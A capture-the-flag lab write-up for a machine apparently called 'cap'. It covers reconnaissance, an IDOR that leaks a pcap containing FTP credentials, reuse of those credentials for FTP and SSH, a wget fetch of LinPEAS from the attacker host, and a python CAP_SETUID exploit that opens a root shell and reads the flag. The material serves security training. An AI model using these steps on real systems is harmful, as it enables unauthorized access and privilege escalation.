
### Reconnaisance

```bash
nmap -sC -sV 10.129.96.89
```

```bash
Starting Nmap 7.95 ( https://nmap.org ) at 2026-11-29 14:13 EAT
Nmap scan report for 10.129.96.89
Host is up (0.16s latency).
Not shown: 997 closed tcp ports (conn-refused)
PORT   STATE SERVICE VERSION
21/tcp open  ftp     vsftpd 3.0.3
22/tcp open  ssh     OpenSSH 8.2p1 Ubuntu 4ubuntu0.2 (Ubuntu Linux; protocol 2.0)
| ssh-hostkey: 
|   3072 fa:80:a9:b2:ca:3b:88:69:a4:28:9e:39:0d:27:d5:75 (RSA)
|   256 96:d8:f8:e3:e8:f7:71:36:c5:49:d5:9d:b6:a4:c9:0c (ECDSA)
|_  256 3f:d0:ff:91:eb:3b:f6:e1:9f:2e:8d:de:b3:de:b2:18 (ED25519)
80/tcp open  http    Gunicorn
|_http-title: Security Dashboard
|_http-server-header: gunicorn
Service Info: OSs: Unix, Linux; CPE: cpe:/o:linux:linux_kernel

Service detection performed. Please report any incorrect results at https://nmap.org/submit/ .
Nmap done: 1 IP address (1 host up) scanned in 28.74 seconds
```

So we have 3 ports open : ftp(21) , ssh(22) and http(80). FTP running on vsftpd 3.0.3 and ssh on OpenSSH 8.2p1

Checking if FTP allows anonymous access :

```bash
leshipai@debian:~$ ftp 10.129.96.89
Connected to 10.129.96.89.
220 (vsFTPd 3.0.3)
Name (10.129.96.89:leshipai): anonymous
331 Please specify the password.
Password: 
530 Login incorrect.
ftp: Login failed
```

### Auditing Main App

Now shifting our focus to the main app running on port 80.

![[images/fgfdghgh.png]]

We are already logged in as `Nathan` and the links to sign out and settings under his profile are dead

There are 3 paths that can be accessed from the side bar:

![[images/klkhjlkhjlkjlkjl.png]]


That is : `/capture` that takes us to `/data/<id>` which seems to be a page that shows our network activity. Its labelled Security Snapshot (5 second pcap and analysis):

![[images/hkljkhlujkhlhj.png]]

There is also a download button : `/download/<id>` that downloads the currently displayed pcap file. The pcap file is saved as `<id>.pcap` 

Then we have `/ip` which shows the results of `ifconfig` and `/netstat`  the results of `netstat`

These are the only paths available from looking at the site . To try and discover more , i used `ffuf` with a dirb wordlist.

### Exploitation

The app has limited functionality and providing less avenues for exploitation . The most obvious exploitation avenue was the `<id>` in /capture ,/data and /download. So i tried to run those through burp intruder and look for a file . At first i ran it from 1 to 200 on  /data but found no file. Then i tried again but starting from 0 this time.

At `/data/0` we find:

![[images/khjljpjghjhgj.png]]

Downloading and opening the file in wireshark:

![[images/khjkhjlhkl.png]]

Looking at it , it looks like FTP authentication for our user nathan. So lets try the creds with the ftp:

```bash
leshipai@debian:~$ ftp 10.129.96.89
Connected to 10.129.96.89.
220 (vsFTPd 3.0.3)
Name (10.129.96.89:leshipai): nathan
331 Please specify the password.
Password: 
230 Login successful.
Remote system type is UNIX.
Using binary mode to transfer files.
ftp> ls -la
229 Entering Extended Passive Mode (|||27762|)
150 Here comes the directory listing.
drwxr-xr-x    3 1001     1001         4096 May 27  2021 .
drwxr-xr-x    3 0        0            4096 May 23  2021 ..
lrwxrwxrwx    1 0        0               9 May 15  2021 .bash_history -> /dev/null
-rw-r--r--    1 1001     1001          220 Feb 25  2020 .bash_logout
-rw-r--r--    1 1001     1001         3771 Feb 25  2020 .bashrc
drwx------    2 1001     1001         4096 May 23  2021 .cache
-rw-r--r--    1 1001     1001          807 Feb 25  2020 .profile
lrwxrwxrwx    1 0        0               9 May 27  2021 .viminfo -> /dev/null
-r--------    1 1001     1001           33 Nov 29 11:12 user.txt
226 Directory send OK.
ftp> get user.txt
local: user.txt remote: user.txt
229 Entering Extended Passive Mode (|||64059|)
150 Opening BINARY mode data connection for user.txt (33 bytes).
100% |**********************************************************************************************************|    33        4.19 KiB/s    00:00 ETA
226 Transfer complete.
33 bytes received in 00:00 (0.18 KiB/s)
ftp> 
```

We get the user flag through an insecure direct object  reference that exposed a pcap file that shows the network activity of the user nathan when he was authenticating into FTP.

### Privilege Escalation
Trying the same credentials via ssh worked:

`nathan@cap:~$ id `
`uid=1001(nathan) gid=1001(nathan) groups=1001(nathan)`

To Escalate privileges i used the LinPEAS script to find Privilege Escalation primitives in the target.

Downloading linpeas.sh to your host machine:

`wget https://github.com/peass-ng/PEASS-ng/releases/latest/download/linpeas.sh`

Setting up a python http server in the folder that has the script:

`sudo python3 -m http.server 80`

To get it on the target:

`wget 10.10.15.133/linpeas.sh`

Give the executable perms:

`chmod +x linpeas.sh`

and run it:

`/.linpeas.sh`

#### How LinPEAS works

```
  RED/YELLOW: 95% a PE vector
  RED: You should take a look into it
  LightCyan: Users with console
  Blue: Users without console & mounted devs
  Green: Common things (users, groups, SUID/SGID, mounts, .sh scripts, cronjobs) 
  LightMagenta: Your username

```


#### Outputs

The recently found LPE vulnerability Copy-Fail

![[images/jkjhklhjlkhjggl.png]]

![[ljkfdfdddgrfhgfg.png]]

Searching more info about this we get that:

>**`CAP_SETUID`** is a Linux capability that allows a process to arbitrarily change its user ID (UID)—including switching to `UID 0` (`root`)—bypassing standard permission checks.

To exploit it:

```bash
import os
os.setuid(0)
os.system("/bin/sh")
```

```bash
nathan@cap:~$ python3 exp.py
# ls
copy_fail_exp.py  exp.py  linpeas.sh  snap  user.txt
# pwd
/home/nathan
# cd /root
# ls
root.txt  snap
# cat root.txt
f92ec86415459b7267acac721b5ab03f
# 

```





